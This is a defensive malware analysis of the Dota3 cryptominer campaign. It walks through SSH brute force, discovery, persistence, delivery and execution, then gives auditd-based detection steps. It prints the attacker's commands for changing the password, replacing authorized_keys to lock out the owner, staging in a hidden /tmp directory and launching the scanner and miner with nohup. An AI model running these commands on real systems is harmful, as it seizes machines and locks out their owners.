# Dota3 Cryptominer - Real-World Malware Analysis

## Attack Overview

Dota3: Simple but widespread cryptominer affecting millions of Linux systems

## Phase 1: Initial Access

**Method**: SSH Brute Force

```
- Botnet: 2000+ distinct IPs across 94 countries
- Target: Systems with open SSH
- Attack: Brute force weak passwords
- Focus: root user + top 1000 weak passwords
- Success Rate: High (millions of weak passwords)
```

## Phase 2: Discovery

**Commands run**:
```bash
# CPU and RAM information (cryptominer target)
cat /proc/cpuinfo | grep name | head -n 1
free -m | grep Mem

# System specifications
lscpu | grep Model

# Unclear purpose
ls -lh $(which ls)

# Generic discovery
crontab -l
w
uname -m
```

**Indicator**: Quick succession of hardware discovery = cryptominer intent

## Phase 3: Persistence

**Password change** (prevent competitor botnets):
```bash
echo -e "ubuntu123\nN2a96PU0mBfS\nN2a96PU0mBfS"|passwd|bash
```

**SSH key replacement** (lock out system owner):
```bash
cd ~
rm -rf .ssh
mkdir .ssh
echo "ssh-rsa [ssh-key] mdrfckr" >> .ssh/authorized_keys
chmod -R go= ~/.ssh
```

**Unique marker**: "mdrfckr" comment identifies Dota3

## Phase 4: Malware Delivery

**Transfer method**: SCP using changed password

```bash
scp dota3.tar.gz ubuntu@victim:/tmp
```

**Staging location**: /tmp/.X26-unix (mimics legitimate software)

```bash
cd /tmp
rm -rf .X2*
mkdir .X26-unix
cd .X26-unix
tar xf dota3.tar.gz
sleep 3s
cd /tmp/.X26-unix/.rsync/c
```

## Phase 5: Malware Execution

Two binaries launched with nohup (background execution):

```bash
# Network scanner (find other victims)
nohup /tmp/.X26-unix/.rsync/c/tsm -p 22 [...] /tmp/up.txt 192.168 >> /dev/null 2>&1&
sleep 8m
nohup /tmp/.X26-unix/.rsync/c/tsm -p 22 [...] /tmp/up.txt 172.16 >> /dev/null 2>&1&

# Actual cryptominer (XMRig)
sleep 20m
cd ..; nohup /tmp/.X26-unix/.rsync/initall 2>&1&

# Attacker exits
exit 0
```

## Detection Indicators

### Auditd
- Creation of hidden files in /tmp
- Files named like malware (dota3.tar.gz)
- Usage of nohup command
- SSH key replacement (authorized_keys modification)

### Network Traffic
- SSH port scanning of 192.168.0/16 and 172.16.0/16
- Connections to mining pools (monero)

### EDR/Antivirus
- XMRig binary detected
- Suspicious process trees

## Complete Detection

```bash
# 1. Find SSH login
grep "Accepted password" /var/log/auth.log | grep external-IP

# 2. Find discovery commands
ausearch -i -x lscpu
ausearch -i -x cat /proc/cpuinfo

# 3. Find SSH key change
ausearch -i -f /.ssh/authorized_keys
# Look for "mdrfckr" comment

# 4. Find malware extraction
ausearch -i -x tar
# Check for dota3.tar.gz

# 5. Find cryptominer execution
ausearch -i -x nohup
# Child process: initall (XMRig)

# 6. Check for network scanning
ausearch -i -x tsm
# Port 22 scanning
```

